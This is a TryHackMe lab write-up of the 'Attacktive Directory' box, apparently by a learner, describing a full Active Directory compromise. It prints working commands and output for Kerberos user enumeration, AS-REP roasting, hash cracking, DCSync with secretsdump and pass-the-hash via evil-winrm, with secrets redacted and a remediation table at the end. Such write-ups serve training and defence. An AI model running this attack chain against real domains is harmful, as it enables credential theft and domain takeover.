# TryHackMe — Attacktive Directory

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Medium |
| **OS** | Windows Server 2019 (Active Directory Domain Controller) |
| **Date** | 2026-12-09 |
| **Skills** | AD enumeration, Kerberos user enumeration (kerbrute), AS-REP Roasting, offline hash cracking, authenticated SMB, DCSync, Pass-the-Hash |

> Flags, passwords and hashes are redacted, following TryHackMe's write-up guidelines.

## Summary

This is my first **Active Directory** box, and it walks through a classic full-domain compromise with no prior credentials:

1. A full-port scan fingerprints a **Domain Controller**. The domain is `spookysec.local`.
2. Anonymous SMB is allowed but exposes no shares, and RPC user enumeration is denied. **Kerberos** (port 88) leaks whether a username exists, so `kerbrute` recovers the real domain users.
3. One account, `svc-admin`, has Kerberos pre-authentication disabled → **AS-REP Roasting** yields a hash that cracks offline.
4. With those credentials, authenticated SMB exposes a non-default `backup` share holding a base64 blob that decodes to the `backup` account's credentials.
5. The `backup` account holds directory-replication rights → **DCSync** (`secretsdump`) dumps every account's NTLM hash, including the Administrator's.
6. **Pass-the-Hash** with the Administrator hash over WinRM (`evil-winrm`) gives a shell as domain Administrator.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -Pn -oN ports.txt <TARGET>
```

The open-port set is the signature of a **Domain Controller**, not a standalone host:

```
53/tcp    open  domain          (DNS)
88/tcp    open  kerberos-sec    (Kerberos auth)
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap            (Active Directory)
445/tcp   open  microsoft-ds    (SMB)
464/tcp   open  kpasswd5
593,636,3268,3269  ldap/rpc variants
3389/tcp  open  ms-wbt-server   (RDP)
5985/tcp  open  wsman           (WinRM)
```

```bash
sudo nmap -p 53,80,88,135,139,389,445,464,3389,5985 -sV -sC -Pn -oN serveis.txt <TARGET>
```

The service scan hands over the names, which AD work depends on:

```
389/tcp  ldap  Microsoft Windows Active Directory LDAP (Domain: spookysec.local, Site: Default-First-Site-Name)
rdp-ntlm-info:
  NetBIOS_Domain_Name: THM-AD
  DNS_Computer_Name: AttacktiveDirectory.spookysec.local
  Product_Version: 10.0.17763   (Windows Server 2019)
```

Kerberos authenticates against *names*, not IPs, so the first move on any AD box is to resolve them locally:

```bash
echo '<TARGET> spookysec.local attacktivedirectory.spookysec.local THM-AD' | sudo tee -a /etc/hosts
```

## 2. Pre-authentication enumeration (no credentials)

**Anonymous SMB** — the server accepts a null session, but lists no shares:

```bash
smbclient -L //<TARGET> -N
# Anonymous login successful  → but the share list is empty
```

**`enum4linux -a`** — the null session is confirmed, direct user listing is blocked, and RID cycling only returns the *default* accounts and groups that ship with every domain:

```
enumdomusers: NT_STATUS_ACCESS_DENIED
querydispinfo: NT_STATUS_ACCESS_DENIED
# RID cycling (range 500-550, 1000-1050) → Administrator, Guest, krbtgt, machine account... no real users
```

No usable foothold yet, and without a single valid username an AD box goes nowhere.

**Kerberos username enumeration.** Kerberos leaks whether a username exists through its pre-authentication responses, so `kerbrute` validates a candidate list *without guessing any password*:

```bash
./kerbrute userenum -d spookysec.local --dc <TARGET> userlist.txt
```

```
VALID USERNAME: james      VALID USERNAME: svc-admin
VALID USERNAME: robin      VALID USERNAME: darkstar
VALID USERNAME: backup     VALID USERNAME: paradox
VALID USERNAME: ori        ...
```

Now there are real accounts to attack.

## 3. AS-REP Roasting → `svc-admin`

If an account has **"Do not require Kerberos pre-authentication"** set, the DC will hand over a chunk of data encrypted with that account's password **without any authentication**. That chunk can be cracked offline — no login attempts, so no account lockout and no noise.

```bash
impacket-GetNPUsers spookysec.local/ -usersfile userlist.txt -no-pass -dc-ip <TARGET>
```

Only `svc-admin` is vulnerable (a service account — the `svc-` prefix is always worth a look):

```
$krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:<redacted>
```

Crack it offline:

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
# svc-admin : <redacted>   (hashcat mode 18200, "Kerberos 5 AS-REP etype 23")
```

## 4. Authenticated SMB → the `backup` account

Any valid credential unlocks enumeration that anonymous access was denied. The share list that was empty before now shows a **non-default** share, `backup`:

```bash
smbclient -L //<TARGET> -U 'svc-admin%<redacted>'
#   ADMIN$  C$  IPC$  NETLOGON  SYSVOL   (all default)
#   backup                               (custom — this is the one)
```

```bash
smbclient //<TARGET>/backup -U 'svc-admin%<redacted>'
smb: \> dir      # backup_credentials.txt
smb: \> get backup_credentials.txt
```

The file is **base64, not a hash** — base64 is reversible encoding, not protection, so it decodes instantly:

```bash
echo '<redacted>' | base64 -d
# backup@spookysec.local:<redacted>
```

## 5. DCSync → every hash in the domain

Domain Controllers replicate password data between each other through the *"Replicating Directory Changes"* right. The `backup` account — presumably created to back the domain up — has been granted that right. With it you can impersonate a DC and ask for every account's hash: this is **DCSync**.

```bash
impacket-secretsdump -just-dc spookysec.local/backup:<redacted>@<TARGET>
```

```
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<redacted>:::
krbtgt:502:...:<redacted>:::
...every domain account...
```

The domain is effectively over: the Administrator's NTLM hash is now in hand.

## 6. Pass-the-Hash → Domain Administrator

In NTLM authentication the **hash is the credential** — Windows compares hashes, not plaintext — so there is no need to crack the Administrator password. WinRM (port 5985) is open, and `evil-winrm` passes the hash directly with `-H`:

```bash
evil-winrm -i <TARGET> -u administrator -H <redacted>
```

```
*Evil-WinRM* PS C:\Users\Administrator\Desktop> whoami
spookysec\administrator
```

As Administrator every desktop is readable:

```powershell
Get-Content C:\Users\svc-admin\Desktop\*.txt      # <redacted>
Get-Content C:\Users\backup\Desktop\*.txt         # <redacted>
Get-Content C:\Users\Administrator\Desktop\*.txt   # <redacted>
```

## Attack chain

```
nmap -Pn → Domain Controller (spookysec.local)
   → anonymous SMB: null session OK, no shares; RPC user enum denied
   → kerbrute: Kerberos user enumeration → real domain users
   → svc-admin has no Kerberos pre-auth → AS-REP Roasting (GetNPUsers)
   → john → svc-admin password
   → authenticated SMB → non-default "backup" share → backup_credentials.txt
   → base64 decode (not a hash!) → backup account credentials
   → backup has replication rights → DCSync (secretsdump) → all NTLM hashes
   → Pass-the-Hash of Administrator over WinRM (evil-winrm -H) → Domain Admin
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| Kerberos pre-authentication disabled on `svc-admin` | Enable pre-auth on all accounts; it is what makes AS-REP Roasting possible |
| Service account with a weak, wordlist-crackable password | Long random passwords or group-Managed Service Accounts (gMSA) |
| Credentials stored in a readable SMB share | Never store credentials in shares; **base64 is encoding, not encryption** |
| `backup` account granted directory-replication (DCSync) rights | Remove DS-Replication rights from non-DC accounts; least privilege |
| Null sessions / anonymous SMB allowed | Restrict anonymous access on the domain |

## Lessons learned

- **The open-port set fingerprints a Domain Controller** (DNS + Kerberos + LDAP + SMB + kpasswd). You know what you are facing before touching it.
- **AD works with names, not IPs** — put the domain and DC into `/etc/hosts` first, or Kerberos tooling breaks.
- **Kerberos leaks usernames.** Pre-auth responses let `kerbrute` enumerate valid users with no credentials and no lockout risk.
- **AS-REP Roasting needs no password guessing.** If pre-auth is off, you pull a hash and crack it offline — quiet, and it never locks an account.
- **base64 is not a hash.** Check whether a blob is a one-way hash (crack it) or reversible encoding (just decode it) before reaching for john/hashcat.
- **DCSync = game over.** Any account with replication rights can dump every hash in the domain, Administrator included.
- **Pass-the-Hash.** The NTLM hash *is* the credential for NTLM auth; you authenticate with it directly instead of cracking it.
- **Re-enumerate the moment you get any credential.** Shares that were empty anonymously exposed the whole next step once authenticated.
